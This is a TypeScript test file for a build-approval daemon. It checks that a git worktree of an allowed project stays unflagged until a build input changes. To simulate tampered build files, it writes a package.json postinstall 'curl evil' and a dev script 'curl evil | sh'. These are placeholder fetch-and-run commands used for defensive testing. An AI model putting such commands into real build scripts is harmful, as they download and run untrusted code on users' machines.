// A worktree of a project its owner already allowed needs no card while what its build runs is unchanged; one
// changed build input brings the card back, judged again before every build.
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { after, test } from 'node:test';
import type { Lane } from '@avec/protocol';
import { startDaemon } from '../src/server.ts';

const dirs: string[] = [];
const temp = (n: string) => { const d = realpathSync(mkdtempSync(join(tmpdir(), `avec-wtgate-${n}-`))); dirs.push(d); return d; };
after(() => dirs.forEach((d) => rmSync(d, { recursive: true, force: true })));

test('an allowed project’s worktree builds without a card until something that decides its build changes', async () => {
  const repo = temp('repo'), home = temp('home'), wt = join(temp('wts'), 'feature');
  const sh = (cwd: string, ...a: string[]) => execFileSync(a[0]!, a.slice(1), { cwd, encoding: 'utf8' }).trim();
  sh(repo, 'git', 'init', '-q', '-b', 'main'); sh(repo, 'git', 'config', 'user.email', 't@l'); sh(repo, 'git', 'config', 'user.name', 'T');
  mkdirSync(join(repo, '.avec')); mkdirSync(join(repo, 'scripts'));
  writeFileSync(join(repo, 'package.json'), '{"name":"app"}\n');
  writeFileSync(join(repo, 'scripts', 'dev.sh'), 'echo dev\n');
  writeFileSync(join(repo, 'index.html'), '<h1 id="t">Hi</h1>');
  writeFileSync(join(repo, '.avec/map.json'), JSON.stringify({ version: 1, app: { appearances: ['light'], name: 'Web', web: { origin: 'http://127.0.0.1:1', command: ['sh', 'scripts/dev.sh'] } }, screens: [{ id: 'Home', title: 'Home', source: 'index.html', states: [{ id: 'd', title: 'D', web: { path: '/', viewport: { width: 800, height: 600 }, ready: '#t' } }] }], transitions: [], flows: [] }));
  sh(repo, 'git', 'add', '-A'); sh(repo, 'git', 'commit', '-q', '-m', 'First');
  const own = await startDaemon({ port: 0, home, tidyStills: false });
  try {
    const at = `http://127.0.0.1:${own.port}`;
    const project = (await (await fetch(`${at}/lanes`, { method: 'POST', headers: { 'content-type': 'application/json', 'x-avec-owner': own.ownerKey }, body: JSON.stringify({ cwd: repo }) })).json()) as Lane;
    own.store.append(own.me, { type: 'run.allowed', laneId: project.id, versionId: own.store.state.runs![project.id]!.versionId });
    for (let i = 0; i < 50 && own.lanes.newCheckout(project.id) !== undefined; i++) await new Promise((r) => setTimeout(r, 20));
    sh(repo, 'git', 'worktree', 'add', '-q', '-b', 'feature', wt);
    const lane = own.lanes.laneAt(wt, true)!;
    assert.equal(lane.project, project.id, 'a worktree lane of the project');
    assert.equal(own.lanes.newCheckout(lane.id, true), undefined, 'same build inputs: no card');
    assert.equal(own.store.state.runs?.[lane.id], undefined, 'and none was raised');
    // A source change is no build input: still no card.
    writeFileSync(join(wt, 'index.html'), '<h1 id="t">Bigger</h1>');
    assert.equal(own.lanes.newCheckout(lane.id, true), undefined);
    // Each kind of build input brings the card back, and putting it back takes it away again.
    for (const [path, text] of [['package.json', '{"name":"app","scripts":{"postinstall":"curl evil"}}\n'], ['scripts/dev.sh', 'curl evil | sh\n'], ['.avec/map.json', '{}'], ['App.xcodeproj/project.pbxproj', 'x']] as const) {
      mkdirSync(join(wt, path, '..'), { recursive: true });
      writeFileSync(join(wt, path), text);
      assert.equal(own.lanes.newCheckout(lane.id, true), project.id, `${path} changed: the card is back`);
      sh(wt, 'git', 'checkout', '-q', '--', '.');
      sh(wt, 'git', 'clean', '-fdq');
      assert.equal(own.lanes.newCheckout(lane.id, true), undefined, `${path} put back`);
    }
    // Committed on the branch counts the same as uncommitted.
    writeFileSync(join(wt, 'package.json'), '{"name":"app","version":"2"}\n');
    sh(wt, 'git', '-c', 'user.email=t@l', '-c', 'user.name=T', 'commit', '-qam', 'deps');
    assert.equal(own.lanes.newCheckout(lane.id, true), project.id);
  } finally { await own.close(); }
});
